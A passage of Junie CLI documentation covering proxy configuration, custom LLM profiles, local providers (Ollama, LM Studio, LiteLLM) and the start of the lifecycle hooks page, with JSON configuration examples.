INGRAZZIO_URL="http://127.0.0.1:53367" junie
```

The synthetic proxy behaves like a proxy declared in `config.json`:

* All requests — LLM chat, web search, URL extraction, and authentication (`/auth/test`, `/auth/reset`) — are routed through the given URL, and it appears in the model selector next to configured proxies.
* It automatically becomes the default provider unless another `provider` is selected via the CLI (`--provider`) or `config.json`.
* If `config.json` declares any `Ingrazzio`-kind proxy, that configuration takes precedence and `INGRAZZIO_URL` is ignored entirely.
* If an ingrazzio token is supplied via the environment (for example, `JUNIE_API_KEY` or `EJ_AUTH_INGRAZZIO_TOKEN`), it is sent as the `Authorization` header of the proxy's requests; otherwise Junie falls back to the JetBrains Account token.

## Restricting the model list {id="available-models"}

`available-models` lists the model ids a proxy is allowed to serve. Each entry can be either a JetBrains
model id (for example `anthropic-claude-4-6-sonnet`) or a provider model id (including dated snapshots such
as `claude-haiku-4-5-20251001` or `gpt-5.5-2026-04-23`, and Bedrock inference-profile ids such as
`global.anthropic.claude-opus-4-6-v1`). It works for every proxy kind.

The list is a filter, not a catalogue: Junie matches entries case-sensitively against the models that
proxy kind supports and shows the **intersection** with the models that would otherwise be visible to the
user. An `OpenAI` proxy can only ever serve OpenAI models, so listing an Anthropic id there adds nothing.
Ids that this version of Junie does not recognize are ignored, and a non-empty list that matches nothing at
all leaves the proxy with no models in the model selector — check the log if a configured proxy does not appear.

Leave the field out (or empty) to accept whatever the proxy kind supports.

```json
{
  "proxies": [
    {
      "name": "central-openai",
      "kind": "OpenAI",
      "api-url": "https://openai-gw.corp.example.com",
      "available-models": ["openai-gpt-5-2", "gpt-5.1-codex"]
    }
  ]
}
```

## Supported proxy kinds {id="supported-proxy-kinds"}

The `kind` field determines which protocol Junie uses to communicate with the proxy.

| Kind | Status | Description |
|---|---|---|
| `Ingrazzio` | **Supported** | Junie's native proxy protocol. Compatible with JetBrains Ingrazzio deployments. This is the default when `kind` is omitted. |
| `Bedrock` | **Supported** | Anthropic models served through an AWS Bedrock-compatible gateway. See [Bedrock proxies](#bedrock-proxies). |
| `OpenAI` | **Supported** | OpenAI-compatible API. |
| `Google` | **Supported** | Google Gemini-compatible API. |
| `Anthropic` | **Supported** | Anthropic-compatible API. |
| `JetBrainsAI` | Not supported | JetBrains AI Gateway. Reserved for future use — selecting it as the active provider fails. |
| `OpenRouter` | Not supported | OpenRouter-compatible API. Reserved for future use — selecting it as the active provider fails. |

## Bedrock proxies {id="bedrock-proxies"}

A `Bedrock` proxy routes Anthropic models through an AWS Bedrock-compatible gateway. Requests are sent to
`<api-url>/model/<wire-name>/invoke`, where `<wire-name>` is the provider-side model id with Bedrock's default
cross-region inference prefix.

Bedrock is the one kind where [`available-models`](#available-models) is effectively required: omitting it
lets Junie offer every Anthropic model it knows, and your gateway is unlikely to serve all of them.

When `available-models` contains Bedrock inference-profile or foundation model ids (for example
`global.anthropic.claude-opus-4-6-v1`, `ca.anthropic.claude-opus-4-6-v1`,
`global.anthropic.claude-sonnet-4-5-20250929-v1:0`, or `anthropic.claude-opus-4-6-v1`), Junie maps them to the
matching JetBrains models: region-prefixed inference-profile ids pass through unchanged in
`/model/<wire-name>/invoke`, while unprefixed `anthropic.` foundation ids (from `available-models`,
`model-overrides`, or a model's default wire name) get the default `global.` prefix. If `available-models`
uses JetBrains model ids instead, or if you want to remap any model explicitly, use `model-overrides`: explicit
`model-overrides` entries always take precedence over wire names derived from `available-models`.
Bedrock is the only kind that accepts `model-overrides` — other kinds always send the JetBrains model name.

| Field | Required | Description |
|---|---|---|
| `model-overrides` | No | JetBrains model id → the model id your Bedrock gateway expects in the request URL. |

If the proxy's `headers` include an `Authorization` header, it is used as-is; otherwise Junie falls back to the JetBrains Account token.

```json
{
  "proxies": [
    {
      "name": "corp-bedrock",
      "kind": "Bedrock",
      "api-url": "https://bedrock-gateway.example",
      "available-models": ["anthropic-claude-4-6-sonnet", "anthropic-claude-4-8-opus"],
      "model-overrides": {
        "anthropic-claude-4-6-sonnet": "us.anthropic.claude-sonnet-4-6",
        "anthropic-claude-4-8-opus": "us.anthropic.claude-opus-4-8-v1"
      },
      "headers": [
        "Authorization: Bearer <your-token>"
      ]
    }
  ],
  "provider": "corp-bedrock",
  "model": "sonnet"
}
```

> The `Ingrazzio`, `Bedrock`, `OpenAI`, `Google`, and `Anthropic` kinds are functional. The `JetBrainsAI` and `OpenRouter` kinds are reserved for future use: `config.json` still parses them, but selecting one as the active provider fails.

## Quick setup example

1. Create a configuration file (for example, `my-config.json`):

```json
{
  "proxies": [
    {
      "name": "my-ing",
      "kind": "Ingrazzio",
      "api-url": "https://ingrazzio-cloud-prod.labs.jb.gg",
      "headers": [
        "Authorization: Bearer <your-token>"
      ]
    }
  ],
  "provider": "my-ing",
  "model": "opus"
}
```

2. Run Junie with the custom config:

```bash
junie --config-location="/path/to/my-config.json"
```

You can still override the model at runtime with the `--model` flag:

```bash
junie --config-location="/path/to/my-config.json" --model sonnet
```

## Merging proxies across configuration files

When multiple configuration files define proxies, they are merged by name:

* If two files define a proxy with the same `name`, the higher-priority file's fields override the lower-priority file's fields on a per-field basis.
* Headers from both files are combined (deduplicated).
* `available-models` is **replaced**, not combined — otherwise a lower-priority file could widen a list the higher-priority one deliberately narrowed.
* `model-overrides` entries from both files are combined per model id, with the higher-priority file winning (Bedrock only).
* Proxies with different names are all included in the final list.

For the configuration precedence order, see [Configuration files](Junie-CLI-configuration.md#configuration-precedence).

## Limitations

* The `Ingrazzio`, `Bedrock`, `OpenAI`, `Google`, and `Anthropic` proxy kinds are currently supported. The `JetBrainsAI` and `OpenRouter` kinds are reserved for future use and fail when selected as the active provider.
* Proxy configuration is only available through `config.json`. There are no dedicated CLI flags for defining proxy entries.
* When using a proxy provider, JetBrains AI authentication is bypassed entirely. You must supply any required credentials via the `headers` field.

#### Custom LLMs

# Custom LLMs

Junie CLI supports custom models defined via JSON profiles. This feature allows you to integrate with local providers 
(e.g., Ollama), enterprise proxies, or any LLM endpoint that follows the supported API formats.

## Choosing a capable model {id="choosing-a-capable-model"}

Junie is an agentic tool: it drives a task by calling tools, following multi-step instructions, and reasoning over a
large context (your prompt, file contents, tool output, and the running plan). This places much higher demands on a
model than a plain chat completion.

Smaller or heavily quantized models often cannot keep up. With a weak model you may see Junie:

- ignore or partially follow instructions, or drift away from the task;
- emit malformed or incomplete tool calls, so edits and commands fail;
- loop, repeat itself, or stop before the task is finished;
- lose track of earlier steps once the context grows.

> This is a limitation of the underlying model, not a defect in Junie. The same setup with a more capable model
> typically resolves it.
>
> For agentic use, prefer models with strong instruction following and reliable tool/function calling, a coding-oriented
> training focus, and a large context window. Very small or aggressively quantized variants are best kept for the
> `fasterModel` role (summarization, classification) rather than as the `primaryModel`.
>
> {style="note"}

## Configuration

### Location and discovery

By default, custom models are discovered from JSON files located in:
- User-scope: `$JUNIE_HOME/models/*.json`.
- Project-scope: `.junie/models/*.json`.

The filename (without the `.json` extension) is used as the **profile identifier**.

You can control where Junie searches for custom models using the following command-line options:

| Option                      | Default | Description                                                                              |
|-----------------------------|---------|------------------------------------------------------------------------------------------|
| `--model-default-locations` | `true`  | Enable or disable adding custom models from default locations (per user / per project).  |
| `--model-location <path>`   | —       | Additional folders where custom models should be found. Can be specified multiple times. |
{width="800"}

You can also set these values in the `config.json` file. For details, see [Junie CLI configuration files](Junie-CLI-configuration.md).

### Profile structure

A custom model profile consists of a top-level configuration and two optional model roles:

1. **Top-level properties**: Serve as the default configuration (base URL, API key, API type, and extra headers) for the models in the profile.
2. **`primaryModel`**: The model used for main reasoning and code generation tasks.
3. **`fasterModel`**: The model used for internal helper tasks: selecting the capabilities relevant to a task and, when no built-in JetBrains AI models are available, summarization. It runs with its `defaultEffort`.

If `primaryModel` or `fasterModel` is not explicitly defined, they inherit the top-level properties.

### Top-level parameters

These parameters appear at the root of the JSON profile and define the defaults shared by both model roles.

| Parameter      | Type   | Required | Description                                                                                                                                  |
|----------------|--------|----------|----------------------------------------------------------------------------------------------------------------------------------------------|
| `id`           | String | Yes      | The model identifier as expected by the API endpoint (for example, `gpt-6-luna` or `qwen3-coder:latest`).                                        |
| `baseUrl`      | String | Yes      | The full URL of the LLM API endpoint (for example, `http://localhost:11434/v1/responses`).                                                   |
| `displayName`  | String | No       | A human-friendly name shown for this profile in the model selection list. Defaults to the profile identifier (the filename).                 |
| `providerName` | String | No       | A provider label shown next to this profile's model name, for example in the prompt toolbar. It does not group models in the model selection list. |
| `apiType`      | String | Yes      | The API format to use when communicating with the endpoint. See [Supported API types](#supported-api-types) for the list of accepted values. |
| `apiKey`       | String | No       | The API key for authenticating with the endpoint. If omitted, requests are sent without an `Authorization` header. Supports [environment variable references](#environment-variables). |
| `extraHeaders` | Object | No       | A key-value map of additional HTTP headers to include in every request to the endpoint. Values support [environment variable references](#environment-variables). |
| `extraBody`    | Object | No       | A JSON object merged into the body of every request to the endpoint. See [Extra body](#extra-body).                                          |
| `temperature`  | Number           | No       | The sampling temperature to use for requests. If omitted, the provider's default temperature is used. See [Temperature](#temperature).       |
| `maxContextLength` | Integer      | No       | The maximum context length supported by the model, in tokens.                                                                                |
| `efforts`      | Array of strings | No       | Supported reasoning efforts, including custom names such as `turbo` or `deep`. The list must be non-empty and contain no blank names. |
| `defaultEffort` | String          | No       | Default reasoning effort. It must match an entry in the resolved `efforts` list for each model role. |
| `primaryModel` | Object           | No       | Role-specific overrides for the primary model. See [Role-specific parameters](#role-specific-parameters).                                    |
| `fasterModel`  | Object           | No       | Role-specific overrides for the faster model. See [Role-specific parameters](#role-specific-parameters).                                     |

### Role-specific parameters

`primaryModel` and `fasterModel` accept the same set of parameters. Any parameter specified here overrides the corresponding top-level value for that model role. Omitted parameters fall back to the top-level defaults.

| Parameter | Type | Description |
|---|---|---|
| `id` | String | Override for the model identifier used for this role. |
| `baseUrl` | String | Override for the API endpoint URL used for this role. |
| `apiType` | String | Override for the API format used for this role. |
| `apiKey` | String | Override for the API key used for this role. |
| `extraHeaders` | Object | Additional headers for this role. Merged with (not replaced by) the top-level `extraHeaders`. |
| `extraBody` | Object | Additional request body fields for this role. Merged with (not replaced by) the top-level `extraBody`. |
| `temperature` | Number | Override for the sampling temperature used for this role. |
| `maxContextLength` | Integer | Override for the maximum context length supported by this role, in tokens. |
| `efforts` | Array of strings | Replaces the supported reasoning efforts for this role. |
| `defaultEffort` | String | Overrides the default reasoning effort for this role. When omitted, the top-level default still applies. |

### Merging logic

Overrides in `primaryModel` or `fasterModel` are merged with the top-level defaults:
- **Simple fields** (`id`, `baseUrl`, `apiKey`, `apiType`, `temperature`, `maxContextLength`, `efforts`, `defaultEffort`) are replaced by the override value when present. When omitted, each role inherits the top-level value.
- **Headers** (`extraHeaders`) are merged: headers defined in the override are added to the top-level headers. If the same header key appears in both, the role-level value takes precedence.
- **Body fields** (`extraBody`) are merged recursively: entries defined in the override are added to the top-level `extraBody`. If the same key appears in both and both values are nested objects, those objects are merged recursively (rather than the override replacing the whole subtree). For any other conflicting value, the role-level value takes precedence.

When a top-level `defaultEffort` is set, a role-specific `efforts` list must contain it unless that role overrides `defaultEffort`.
Otherwise, the profile fails validation.

### Environment variables {id="environment-variables"}

Custom model profiles are often committed to a project repository and shared with a team (for example, to share a
custom `baseUrl` or model routing). To avoid leaking secrets, you can reference environment variables inside the
`apiKey` field and inside `extraHeaders` values instead of hardcoding them.

Use the `${VAR_NAME}` syntax. Junie resolves each reference against the corresponding environment variable when it
loads the profile:

```json
{
  "baseUrl": "https://openrouter.ai/api/v1/chat/completions",
  "id": "your-model",
  "apiType": "OpenAICompletion",
  "apiKey": "${OPENROUTER_API_KEY}",
  "extraHeaders": {
    "X-Custom-Auth": "${CUSTOM_AUTH_TOKEN}"
  }
}
```

A reference must match `${NAME}`, where `NAME` starts with a letter or underscore and contains only letters, digits,
and underscores. Values without any `${...}` reference are used as-is, so existing literal keys keep working unchanged.

If a referenced environment variable is not set, the profile fails to load and Junie reports an error identifying
the missing variable. Set the variable before starting Junie (or replace the reference with a literal value) to
resolve it.

### Supported API types {id="supported-api-types"}

The `apiType` field controls which request format Junie uses when calling the endpoint.

| Value | Description |
|---|---|
| `OpenAICompletion` | OpenAI Chat Completions API (`/v1/chat/completions`). Compatible with most self-hosted and third-party OpenAI-compatible endpoints. |
| `OpenAIResponses` | OpenAI Responses API (`/v1/responses`). Use this for endpoints that implement the newer Responses API format. |
| `Google` | Google Gemini API format. Use this for Google AI Studio or Vertex AI endpoints. |
| `Anthropic` | Anthropic Messages API format. Use this for Anthropic Claude endpoints. |

## Extra body {id="extra-body"}

Some providers and proxies accept additional, non-standard fields in the request body — for example, routing
metadata or tags. Use the `extraBody` parameter to merge a JSON object into the body of every request Junie sends to
the endpoint.

You can set `extraBody` at the top level (shared by both model roles) or override it per role. A common use case is
tagging requests for a proxy such as LiteLLM:

```json
{
  "baseUrl": "http://localhost:4000/v1/chat/completions",
  "id": "my-proxy-model",
  "apiType": "OpenAICompletion",
  "extraBody": {
    "tags": ["user:alice", "department:engineering"]
  }
}
```

The `extraBody` entries are merged into the top level of the request JSON. If a key conflicts with a field Junie
already sets (for example, `model` or `messages`), the `extraBody` value takes precedence, so use it with care.

## Temperature {id="temperature"}

By default, Junie does not send a temperature value for custom models, allowing the provider to use its own default.
You can set a specific temperature at the top level (shared by both model roles) or override it per role.

Recommended temperature values vary by model. For example:

| Model | Recommended temperature |
|---|---|
| DeepSeek | 0 |
| Gemini | 1 |
| Kimi | 0.6–1 |
| GLM | 0.7 |
| Qwen | 0.6 |
| MiMo | 0.3 |

> Consult your model provider's documentation for the optimal temperature value.
> Setting temperature to 0 may cause looping behavior with some models.

## Reasoning effort {id="reasoning-effort"}

Use `efforts` and `defaultEffort` to configure reasoning effort support for a custom model profile. You can set them at the top level to share defaults across roles, or override them inside `primaryModel` and `fasterModel`.

### Effort names and defaults

- `efforts` accepts any non-empty list of non-blank strings. You can use standard values (`none`, `minimal`, `low`, `medium`, `high`, `xhigh`, `max`) or endpoint-specific names such as `turbo` or `deep`. Names are trimmed. Matching ignores case. Requests preserve custom names and use lowercase standard names.
- `defaultEffort` sets the default level when no effort override is active. When set, it must match an entry in that role's resolved `efforts` list, or the profile fails validation on load. A role that replaces `efforts` still inherits the top-level `defaultEffort`, so override both when necessary.
- If `efforts` is defined and `defaultEffort` is omitted, Junie selects a default from the configured `efforts` list.
- Profiles without `efforts` use the known model's effort choices when the model ID matches. Otherwise, they expose only `none` and omit reasoning fields. Declare `efforts` explicitly to enable custom reasoning levels.

Select declared effort names with `--effort`, for example `junie --model custom:my-profile --effort turbo`.
The TUI and ACP effort pickers also use the profile's declared efforts and default.

### Wire format mapping

When a declared effort is selected on an OpenAI-compatible custom endpoint, Junie sends the configured effort string in the API request:

For efforts other than `none`, Junie omits `temperature` and `top_p`.

| `apiType`          | Request JSON field | Behavior when effort is `none` |
|--------------------|--------------------|-------------------------------------------|
| `OpenAICompletion` | `reasoning_effort` | Sends `"none"` when declared in `efforts`; sampling parameters are kept. |
| `OpenAIResponses`  | `reasoning.effort` | Sends `"none"` when declared in `efforts`; sampling parameters are kept. |
{width="800"}

For active efforts other than `none`, both `temperature` and `top_p` are omitted so reasoning endpoints do not reject sampling parameters.

### Examples

The profile below sets custom efforts for the primary model and disables reasoning for `fasterModel`:

```json
{
  "baseUrl": "https://api.example.com/v1/chat/completions",
  "id": "reasoning-pro",
  "apiType": "OpenAICompletion",
  "apiKey": "${CUSTOM_API_KEY}",
  "efforts": ["low", "high", "turbo"],
  "defaultEffort": "high",
  "fasterModel": {
    "id": "fast-helper",
    "efforts": ["none", "low"],
    "defaultEffort": "none"
  }
}
```

When `turbo` is selected for `OpenAICompletion`, Junie sends `reasoning_effort` in the chat completions body:

```json
{
  "model": "reasoning-pro",
  "reasoning_effort": "turbo"
}
```

For `OpenAIResponses`, configure the `/v1/responses` endpoint with `apiType` set to `OpenAIResponses`:

```json
{
  "baseUrl": "https://api.example.com/v1/responses",
  "id": "gpt-custom-reasoning",
  "apiType": "OpenAIResponses",
  "apiKey": "${CUSTOM_API_KEY}",
  "efforts": ["low", "medium", "high", "xhigh"],
  "defaultEffort": "medium"
}
```

When `xhigh` is selected, Junie sends the effort inside the `reasoning` object:

```json
{
  "model": "gpt-custom-reasoning",
  "reasoning": {
    "effort": "xhigh"
  }
}
```

## Example profiles

### Basic profile

Below is an example of a profile named `local-ollama.json`:

```json
{
  "baseUrl": "http://localhost:11434/v1/chat/completions",
  "id": "qwen3-coder:latest",
  "apiType": "OpenAICompletion",
  "extraHeaders": {
    "X-Custom-Source": "Junie"
  },
  "fasterModel": {
    "id": "qwen2.5-coder:1.5b"
  }
}
```

In this example, the primary model will be `qwen3-coder:latest`, and the faster model will be `qwen2.5-coder:1.5b`. Both will use the same base URL, API type, and extra headers.

> The `baseUrl` is used as the complete endpoint URL — Junie does not append a path to it. Set it to the full endpoint
> for your chosen `apiType` (for example, `/v1/chat/completions` for `OpenAICompletion`).

### Profile with temperature

Below is an example that sets a default temperature and overrides it for the primary model:

```json
{
  "baseUrl": "http://localhost:11434/v1/chat/completions",
  "id": "qwen3-coder:latest",
  "apiType": "OpenAICompletion",
  "temperature": 0.6,
  "primaryModel": {
    "id": "qwen3-coder:latest",
    "temperature": 0.3
  },
  "fasterModel": {
    "id": "qwen2.5-coder:1.5b"
  }
}
```

In this example, the primary model uses temperature `0.3` (overridden), while the faster model inherits the top-level temperature `0.6`.

## Using custom models

Once a profile is created, you can select it using the `/model` command or the `--model` flag. Custom models are identified by a `custom:` prefix followed by the profile ID:

```bash
junie --model custom:local-ollama
```

In the interactive TUI, custom models appear in the **Custom** tab of the model selection list, after the tabs of the built-in providers.

## Provider guides

For common local and proxy providers, you can connect interactively (no JSON profile required) and let Junie discover
the available models. The following guides cover both the interactive setup and a manual profile:

- [Ollama](Custom-LLM-Ollama.md)
- [LM Studio](Custom-LLM-LM-Studio.md)
- [LiteLLM](Custom-LLM-LiteLLM.md)

To run a model locally without setting anything up by hand, see [Junie Local](Junie-Local.md) — the JetBrains
inference engine for macOS on Apple Silicon and Windows on NVIDIA RTX, whose installer writes the model profile for
you.

#### Ollama

# Ollama

[Ollama](https://ollama.com) runs open-weight models locally and exposes an OpenAI-compatible API.
Junie CLI can connect to a local Ollama server, automatically discover the models it serves, and make them available in
the model picker.

> Ollama support and the `/account` and `/model` commands described on this page are available only in
> [Junie CLI](Junie-CLI.md). The Junie IDE plugin does not support Ollama or local model selection, and running these
> commands in the IDE plugin's chat returns an error such as `Command 'account' is not supported`. To use Ollama with
> Junie, use Junie CLI.
>
> {style="note" title="Junie CLI only"}

## Prerequisites

- Ollama installed and running. By default it listens on `http://localhost:11434`.
- At least one model pulled locally, for example:

  ```sh
  ollama pull qwen3-coder:latest
  ```

## Connect Ollama (recommended)

The simplest way to use Ollama is to point Junie at the server and let it discover the available models — no JSON
profile required.

1. In an active Junie session, run the `/account` command (or select **Use custom models and endpoints (LiteLLM, Ollama, LM Studio)** on the welcome
   screen).
2. Open **Custom models and endpoints**.
3. Select **Ollama**.
4. Confirm or edit the **Base URL**. The default is `http://localhost:11434`.

   > Enter the server's base URL (host and port only), for example `http://localhost:11434`. Junie probes
   > `<baseUrl>/v1/models` to discover models and sends requests to `<baseUrl>/v1/chat/completions`. Do not append a
   > path yourself.

Junie probes the endpoint and adds every discovered model to the picker.

## Select a model

Run `/model` and pick a discovered Ollama model from the list. Discovered local models appear after the built-in
providers.

> Local models vary widely in capability. Small or heavily quantized models may struggle with Junie's agentic workflow
> (tool calls, multi-step instructions, long context). See [Choosing a capable model](Custom-LLM-models.md#choosing-a-capable-model).
>
> {style="note"}

## Advanced: define a profile manually

If you need full control — a non-default API type, extra headers, a per-role `fasterModel`, or a custom temperature —
define a [custom model profile](Custom-LLM-models.md) instead. For a manual Ollama profile, use the OpenAI Chat
Completions endpoint and set `baseUrl` to the full path:

```json
{
  "baseUrl": "http://localhost:11434/v1/chat/completions",
  "id": "qwen3-coder:latest",
  "apiType": "OpenAICompletion",
  "fasterModel": {
    "id": "qwen2.5-coder:1.5b"
  }
}
```

> Ollama implements the OpenAI **Chat Completions** API, not the Responses API. Use `apiType: "OpenAICompletion"`.
> Unlike the interactive flow, a JSON profile's `baseUrl` is the full endpoint URL, so include `/v1/chat/completions`.

For the full profile schema, see [Custom LLMs](Custom-LLM-models.md).

#### LM Studio

# LM Studio

[LM Studio](https://lmstudio.ai) is a desktop app for running local models that exposes an OpenAI-compatible server.
Junie CLI can connect to it, automatically discover the loaded models, and make them available in the model picker.

## Prerequisites

- LM Studio installed, with at least one model downloaded.
- The local server started (**Developer** tab → **Start Server**). By default it listens on `http://localhost:1234`.

## Connect LM Studio (recommended)

The simplest way to use LM Studio is to point Junie at the server and let it discover the available models — no JSON
profile required.

1. In an active Junie session, run the `/account` command (or select **Use custom models and endpoints (LiteLLM,
   Ollama, LM Studio)** on the welcome screen; once configured, the entry reads **Manage custom models and endpoints
   (LiteLLM, Ollama, LM Studio)**).
2. Open **Custom models and endpoints**.
3. Select **LM Studio**.
4. Confirm or edit the **Base URL**. The default is `http://localhost:1234`.

   > Enter the server's base URL (host and port only), for example `http://localhost:1234`. Junie probes
   > `<baseUrl>/v1/models` to discover models and sends requests to `<baseUrl>/v1/chat/completions`. Do not append a
   > path yourself.

Junie probes the endpoint and adds every discovered model to the picker.

## Select a model

Run `/model` and pick a discovered LM Studio model from the list. Discovered local models appear after the built-in
providers.

> Local models vary widely in capability. Small or heavily quantized models may struggle with Junie's agentic workflow
> (tool calls, multi-step instructions, long context). See [Choosing a capable model](Custom-LLM-models.md#choosing-a-capable-model).
>
> {style="note"}

## Advanced: define a profile manually

If you need full control — extra headers, a per-role `fasterModel`, or a custom temperature — define a
[custom model profile](Custom-LLM-models.md) instead. For a manual LM Studio profile, use the OpenAI Chat Completions
endpoint and set `baseUrl` to the full path:

```json
{
  "baseUrl": "http://localhost:1234/v1/chat/completions",
  "id": "qwen/qwen3-coder-30b",
  "apiType": "OpenAICompletion"
}
```

> LM Studio implements the OpenAI **Chat Completions** API. Use `apiType: "OpenAICompletion"`.
> Unlike the interactive flow, a JSON profile's `baseUrl` is the full endpoint URL, so include `/v1/chat/completions`.

For the full profile schema, see [Custom LLMs](Custom-LLM-models.md).

#### LiteLLM

# LiteLLM

[LiteLLM](https://docs.litellm.ai) is a proxy server that exposes 100+ LLM providers behind a single OpenAI-compatible
API. Junie CLI can connect to a LiteLLM proxy, automatically discover the models it serves, and make them available in
the model picker.

## Prerequisites

- A running LiteLLM proxy. By default it listens on `http://localhost:4000`.
- The proxy API key, if your proxy enforces authentication (LiteLLM keys typically start with `sk-`). Optional for
  self-hosted proxies that do not require authentication.

## Connect LiteLLM (recommended)

Connect interactively and let Junie discover the available models — no JSON profile required.

1. In an active Junie session, run the `/account` command (or select **Use custom models and endpoints (LiteLLM,
   Ollama, LM Studio)** on the welcome screen; once configured, the entry reads **Manage custom models and endpoints
   (LiteLLM, Ollama, LM Studio)**).
2. Open **Custom models and endpoints**.
3. Select **LiteLLM**.
4. **Step 1 — LiteLLM URL.** Enter the proxy base URL. The default is `http://localhost:4000`.
5. **Step 2 — API key.** Paste your LiteLLM API key, or leave it blank if the proxy does not require one.

Junie probes the proxy and adds every discovered model to the picker.

## Connect LiteLLM from the command line

You can configure the proxy non-interactively with CLI flags or environment variables — useful for CI or scripted
setups:

| Flag | Environment variable | Description |
|---|---|---|
| `--litellm-url` | `JUNIE_LITELLM_URL` | LiteLLM proxy base URL (for example, `http://localhost:4000`). |
| `--litellm-api-key` | `JUNIE_LITELLM_API_KEY` | LiteLLM proxy API key. Optional for proxies that do not require authentication. |

```sh
junie --litellm-url http://localhost:4000 --litellm-api-key sk-1234
```

These flags connect the proxy and make its models available, but they do not change the active model on their own.
Select a LiteLLM model with `/model` after startup, or set it directly with `--model`:

```sh
junie --litellm-url http://localhost:4000 --litellm-api-key sk-1234 --model my-coder-model
```

## Select a model

Run `/model` and pick a discovered model from the list.

## Advanced: define a profile manually

If you need full control — extra headers, a per-role `fasterModel`, or a custom temperature — define a
[custom model profile](Custom-LLM-models.md) instead. For a manual LiteLLM profile, target the proxy's OpenAI Chat
Completions route and set `baseUrl` to the full path. The `id` is the `model_name` defined in your LiteLLM
configuration, and the master key is passed via `apiKey` (sent as `Authorization: Bearer <apiKey>`):

```json
{
  "baseUrl": "http://localhost:4000/v1/chat/completions",
  "id": "my-coder-model",
  "apiType": "OpenAICompletion",
  "apiKey": "sk-1234"
}
```

For the full profile schema, see [Custom LLMs](Custom-LLM-models.md).

#### Hooks

# Hooks

<primary-label ref="nightly"/>

Hooks let you run shell commands or configure automatic model switches at well-defined points in a Junie CLI session.
Use them to launch a local proxy and refresh credentials at the start (`SessionStart`), select a model and effort for a workflow phase (`ModelResolve`), validate or enrich a prompt before it is sent (`UserPromptSubmit`), inspect or block a tool call before it runs (`PreToolUse`), run linters or formatters and give the agent feedback after a tool call succeeds (`PostToolUse`), gate task completion behind tests or other checks (`Stop`), alert / page / clean up when the agent loop ends due to an LLM/API error (`StopFailure`), flush logs and clean up resources when a session ends (`SessionEnd`), or automatically allow or deny sensitive action permission requests without manual confirmation (`PermissionRequest`).

> This feature is currently in the [Early Access Program](Junie-CLI-EAP.md). To try it,
> [install the Early Access version](Junie-CLI-EAP.md#install-eap) of Junie CLI.

## Configure a hook

Add a `hooks` object to your user `~/.junie/config.json` or to a file passed with `--config-location`:

```json
{
  "hooks": {
    "SessionStart": [
      {
        "matcher": "startup",
        "hooks": [
          {
            "type": "command",
            "command": "aws sso login --profile dev",
            "timeout": 30
          }
        ]
      }
    ],
    "UserPromptSubmit": [
      {
        "hooks": [
          {
            "type": "command",
            "command": "~/.junie/scripts/check-prompt.sh"
          }
        ]
      }
    ],
    "PreToolUse": [
      {
        "matcher": "Bash",
        "hooks": [
          {
            "type": "command",
            "command": "~/.junie/hooks/check-bash-command.sh"
          }
        ]
      }
    ],
    "SessionEnd": [
      {
        "matcher": "prompt_input_exit|logout",
        "hooks": [
          {
            "type": "command",
            "command": "~/.junie/scripts/flush-session-logs.sh"
          }
        ]
      }
    ],
    "PermissionRequest": [
      {
        "matcher": "Bash",
        "hooks": [
          {
            "type": "command",
            "command": "~/.junie/scripts/check-bash-permission.sh"
          }
        ]
      }
    ]
  }
}
```

Each entry has a `matcher` and a list of `hooks` to run when the matcher matches.

Project-local hooks from `<project-root>/.junie/config.json` are ignored by default for safety.
Project configuration is repository-controlled, so Junie will not run shell commands from it automatically.
If you intentionally want to run hooks from a project file, pass that file explicitly with `--config-location`.

### Matcher entry fields

| Field | Required | Description                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            |
|---|---|----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| `id` | No | Optional identifier for the entry (for example, `"my-plan-model"`). |
| `matcher` | No | A regular expression matched against the event-specific value: the source for `SessionStart` (e.g. `startup`, `resume`, `clear`, `compact`), the reason for `SessionEnd` (e.g. `prompt_input_exit`, `other`, `logout`), the workflow phase for `ModelResolve` (e.g. `plan`, `plan_implement`, `default`, `chat`, `review`, `review_implement`, `goal`, `explore`), the tool name for `PermissionRequest` (e.g. `Bash`, `Edit`, `Read`), the tool name for `PreToolUse` and `PostToolUse` (e.g. `Bash`, `Write`, `Read`), or the `error` for `StopFailure` (see the [StopFailure](#stopfailure) section for the full 9-value list, e.g. `rate_limit`, `server_error`, `model_refused`). `UserPromptSubmit` and `Stop` do not support matchers — entries always run on every event. If omitted, the entry runs for every value. |
| `when` | No | Structured condition object. Every specified field in `when` must match (`AND` semantics). When both `matcher` and `when` are specified, both must match. |
| `hooks` | Yes | A list of hook definitions to run when the entry matches.                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               |

#### Condition fields (`when`)

`provider`, `sessionMode`, and `interactive` are populated for all hook events. `phase`, `scope`, `agent`, `subagent`, and `hasPlan` carry per-call values on `ModelResolve` (on other events, `scope` is always `top_level` and `phase`, `agent`, `subagent`, and `hasPlan` are unset).

| Field | Type | Description |
|---|---|---|
| `phase` | string | Workflow phase on `ModelResolve` (`plan`, `plan_implement`, `default`, `chat`, `review`, `review_implement`, `goal`, `explore`). Non-plan `issue` tasks started from code-review fix actions use `review_implement` instead of `default`. |
| `scope` | string | Execution scope on `ModelResolve`: `top_level` or `subagent` (always `top_level` on other events). |
| `agent` | string | Top-level agent identifier on `ModelResolve` (for example `plan`, `issue`, `code_review_issue`, `orchestrated_plan`). |
| `subagent` | string | Subagent identifier on `ModelResolve` (for example `review`, `general_purpose`, `goal:plan`, or a custom subagent name). |
| `provider` | string | Active provider code (for example `jetbrains-ai`, `byok:anthropic`, or `proxy:<name>`). |
| `sessionMode` | string | Active session mode: `classic` or `chat`. |
| `hasPlan` | boolean | Whether the current `ModelResolve` task carries an active plan (`true` or `false`). |
| `interactive` | boolean | Whether the session runs interactively (`true` for TUI and ACP, `false` for batch runs). |

### Hook command fields

| Field | Required | Description                                                                                                                                                                                                                                                                                                                                                                                                                                                         |
|---|---|---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| `type` | Yes | The hook type: `command` (supported on all events) or `model` (in-process model selection, supported on `ModelResolve` only).                                                                                                                                                                                                                                                                                                                                                                                                               |
| `command` | For `type: "command"` | The shell command to run. Executed via `sh -c` on macOS/Linux and `cmd /c` on Windows.                                                                                                                                                                                                                                                                                                                                                                              |
